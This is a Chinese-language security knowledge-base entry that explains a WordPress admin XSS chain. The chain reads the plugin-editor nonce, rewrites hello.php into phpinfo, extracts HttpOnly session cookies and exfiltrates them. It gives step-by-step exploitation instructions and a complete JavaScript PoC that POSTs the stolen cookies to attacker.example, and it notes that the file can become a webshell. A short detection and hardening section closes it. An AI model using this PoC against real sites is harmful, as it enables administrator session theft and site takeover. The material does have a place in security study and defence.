---
id: web-generic-xss-wordpress-plugin-editor-write-phpinfo-read-httponly-cookie
title: WordPress 后台 XSS 经 plugin-editor.php 读 nonce 把 hello.php 改成 phpinfo：再从 phpinfo 的 HTTP_COOKIE 行解析出 HttpOnly 会话 Cookie 外带
type: scenario
domain: web
path: web/generic/xss
technique: wordpress-plugin-editor-phpinfo-httponly-cookie-theft-xss
tags:
- xss
- wordpress
- plugin-editor
- phpinfo
- httponly
- cookie-theft
- nonce
- xhr
- wp-admin
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:17:35+08:00'
  notes: 已对照原文核对：plugin-editor.php?file=hello.php 读 _wpnonce、写 phpinfo、访问 hello.php 并从 HTTP_COOKIE 行读 Cookie 再 XHR 外带的步骤与 PoC 和原文一致（截图 05/07/08 对应）；默认自带插件标识按原文保留。
url: /docs/web/generic/xss/web-generic-xss-wordpress-plugin-editor-write-phpinfo-read-httponly-cookie/
draft: false
kb_aliases:
- WordPress XSS 读 HttpOnly
- plugin-editor 写 phpinfo
- hello.php phpinfo
- HTTP_COOKIE 行 窃取 cookie
- wpnonce 正则读取
- WordPress 插件编辑器 XSS
---

## 一句话结论

WordPress 后台 XSS（如后台反射型）在 wp-admin 同源执行后，可借管理员自带的插件编辑器：先 GET `wp-admin/plugin-editor.php?file=hello.php`，用正则 `/nonce" value="([^"]*?)"/` 取到 `_wpnonce`，再 POST `_wpnonce=...&newcontent=<?php phpinfo();?>&action=update&file=hello.php` 把默认存在的 `hello.php` 改写为 phpinfo；随后请求 `/wp-content/plugins/hello.php` 拿到 phpinfo 页，从其中 `HTTP_COOKIE` 行（`HTTP_COOKIE </td><td class="v">...`）正则抓出登录 Cookie（含 HttpOnly 的 `wordpress_...`），XHR 外带——借此绕过 HttpOnly 读管理员会话 Cookie。

## 原理

- **HttpOnly 限制**：WordPress 登录 Cookie（`wordpress_aaa...`、`wordpress_logged_in_aaa...` 等）是 HttpOnly（原文截图 04：两枚 Cookie 的 HttpOnly 列均为勾选），JS `document.cookie` 读不到。
- **同源 + nonce**：XSS 在 wp-admin 源内执行，对 `wp-admin/*.php` 的 XHR 自动带管理员 Cookie；WordPress 的 CSRF 防护靠 `_wpnonce`，但 nonce 就嵌在目标页 HTML 中（`<input type="hidden" id="_wpnonce" name="_wpnonce" value="00b19dcb1a" />`），同源 JS 先 GET 页面再正则读即可。
- **插件编辑器**：`wp-admin/plugin-editor.php?file=hello.php` 是后台插件文件编辑器；`action=update` 会把 `newcontent` 写进 `file` 指定的插件文件。Hello Dolly 的 `hello.php` 是 WordPress 默认自带，文件必在。
- **写 phpinfo**：POST `_wpnonce=<nonce>&newcontent=<?php phpinfo();?>&action=update&file=hello.php`；再访问 `http://<site>/wp-content/plugins/hello.php`，得到 phpinfo 输出（截图 05）。
- **phpinfo 泄漏 HTTP_COOKIE**：phpinfo 会把本次请求的 `HTTP_COOKIE` 请求头整行打印（原文截图 07：`HTTP_COOKIE </td><td class="v">wordpress_aaa...=test|1502352603|...; wordpress_logged_in_aaa...=...; wp-settings-...; wordpress_test_cookie=WP+Cookie+check;`）。该请求由管理员会话发起，Cookie 头就是管理员的。
- **读出与外带**：`/HTTP_COOKIE <\/td><td class="v">[\w=;% \-\+\s]+<\/td/.exec(c.responseText)` 取整行，XHR POST 到攻击者（原文截图 08：收到 `cookie=...wordpress_aaa...`）。

## 触发条件

- 目标为 WordPress，管理员后台可访问且 `plugin-editor.php` 未被禁用（wp-config.php 未设 `DISALLOW_FILE_EDIT`）。
- 存在能在 wp-admin 同源执行的 XSS（原文为后台反射型 XSS）。
- 受害者（管理员）已登录或 XSS 在其会话下触发。
- 攻击者能接收外带数据。

## 利用步骤

1. 取得 wp-admin 同源 XSS（如 [[web-generic-xss-wordpress-referrers-rangeend-rangestart-reflected-cve-2017-10991]]）。
2. `url = window.location.href; url = url.split('wp-admin')[0]` 求站点根。
3. GET `url + 'wp-admin/plugin-editor.php?file=hello.php'`，`/nonce" value="([^"]*?)"/.exec(a.responseText)[1]` 取 nonce。
4. POST 同 URL：`_wpnonce=<nonce>&newcontent=<?php phpinfo();?>&action=update&file=hello.php`（`Content-Type: application/x-www-form-urlencoded`）。
5. GET `url + 'wp-content/plugins/hello.php'`，正则提取 `HTTP_COOKIE` 行，XHR POST 到攻击者。
6. 用窃得的 Cookie 重放管理员会话。

## PoC

```javascript
url = window.location.href;
url = url.split('wp-admin')[0];
p = 'wp-admin/plugin-editor.php?';
q = 'file=hello.php';
s = '<?php phpinfo();?>';

a = new XMLHttpRequest();
a.open('GET', url+p+q, 0);
a.send();

ss = '_wpnonce=' + /nonce" value="([^"]*?)"/.exec(a.responseText)[1] +
'&newcontent=' + s + '&action=update&file=hello.php';

b = new XMLHttpRequest();
b.open('POST', url+p+q, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send(ss);

b.onreadystatechange = function(){
   if (this.readyState == 4) {
        p_url = url + 'wp-content/plugins/hello.php';
        c = new XMLHttpRequest();
        c.open('GET', p_url, 0);
        c.send();
        sss = /HTTP_COOKIE <\/td><td class="v">[\w=;% \-\+\s]+<\/td/.exec(c.responseText);
        var d = new XMLHttpRequest();
        d.open('POST', 'http://attacker.example/', true);
        d.setRequestHeader("Content-type","application/x-www-form-urlencoded");
        d.send('cookie='+sss);
   }
};
```

phpinfo 里被读取的行（示意）：

```text
HTTP_COOKIE  wordpress_aaa...=test|1502352603|...; wordpress_logged_in_aaa...=...; wp-settings-...; wordpress_test_cookie=WP+Cookie+check;
```

## 变体与关联

- 变体：如果有可直接访问的 phpinfo/调试页，XSS 直接 fetch 即可（[[web-generic-xss-httponly-cookie-leak-phpinfo-apache-400]]）；某备份插件的 `subaction=phpinfo` 也能拿 phpinfo（[[web-generic-xss-wordpress-backup-plugin-admin-ajax-curl-ssrf]]）。
- 变体：`hello.php` 也可被改写成 webshell/后门插件（[[web-generic-xss-wordpress-plugin-editor-backdoor-plugin-activate]]）；不写文件、直接装插件的路线见 [[web-generic-xss-wordpress-update-php-install-plugin-nonce]]。
- 相关：[[web-generic-xss-wordpress-gutenberg-shortcode-entity-decode-stored-xss]]、[[web-generic-xss-wordpress-oembed-iframe-title-attribute-breakout]]（同为 XSS→WP 后台接管）。
- 边界：`DISALLOW_FILE_EDIT` 为 true 时 plugin-editor 不可用；nonce 正则依赖页面结构（随版本变化）；phpinfo 被禁用时找其它回显请求头的页面。

## 检测与防御

- 修复：在 wp-config.php 定义 `DISALLOW_FILE_EDIT` 禁用插件/主题编辑器；后台页面输出转义并加 CSP。
- 不要把 phpinfo 等调试页放在生产；被写出的 phpinfo 文件用完即删。
- 检测：`plugin-editor.php` 的 `action=update` 请求（`newcontent` 含 `phpinfo(`、`eval`、`system` 等）；对 `wp-content/plugins/hello.php` 的异常访问；向外部域发 `cookie=` 的 XHR 外带。
